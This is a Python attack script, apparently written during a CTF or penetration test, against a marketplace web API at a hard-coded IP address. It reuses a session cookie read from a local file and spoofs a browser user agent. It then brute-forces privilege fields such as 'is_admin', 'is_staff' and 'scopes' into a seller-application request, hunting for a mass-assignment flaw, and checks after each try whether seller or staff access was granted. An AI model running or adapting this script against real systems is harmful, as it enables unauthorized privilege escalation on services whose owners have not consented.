import json, urllib.request, urllib.error, sys
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=None
for l in open('/tmp/lum3.txt'):
    if 'lsid' in l: lsid=l.strip().split('\t')[-1]
H={'Content-Type':'application/json','User-Agent':UA,'Cookie':'lsid='+lsid}
def req(path, data=None, method=None):
    r=urllib.request.Request(B+path, data=json.dumps(data).encode() if data is not None else None, headers=H, method=method)
    try:
        with urllib.request.urlopen(r, timeout=20) as resp:
            return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()
def check():
    s,b=req('/api/seller/bulk', {"manifest":"{}","sig":"x"})
    sc = 'seller scope required' not in b
    s2,b2=req('/internal')
    st = 'Staff scope required' not in b2
    return sc, st, b[:200]
fields = [
 ('scope','seller'),('scope','staff'),('scopes',['seller']),('scopes',['staff']),
 ('staff',True),('is_staff',True),('is_admin',True),('admin',True),('seller',True),('is_seller',True),
 ('active',True),('activated',True),('seller_active',True),('seller_scope',True),
 ('permission','seller'),('permissions',['seller']),('privileges',['seller']),
 ('user_type','seller'),('type','seller'),('account_type','seller'),('access','seller'),('grant','seller'),
 ('verified',True),('approved',True),('bond_paid',True),('status','active'),('tier','seller'),
]
for f,v in fields:
    payload={"store":"SpiceRoute","profile":{"description":"x"}, f: v}
    s,b=req('/api/seller/apply', payload)
    print('APPLY',f,v,'->',b[:150], flush=True)
    if 'not allowed' in b: continue
    sc,st,bb=check()
    print('   CHECK seller_scope',sc,'staff',st,bb[:120], flush=True)
    if sc or st:
        print('!!! SCOPE CHANGED', f, v, flush=True)
        break
print('done')
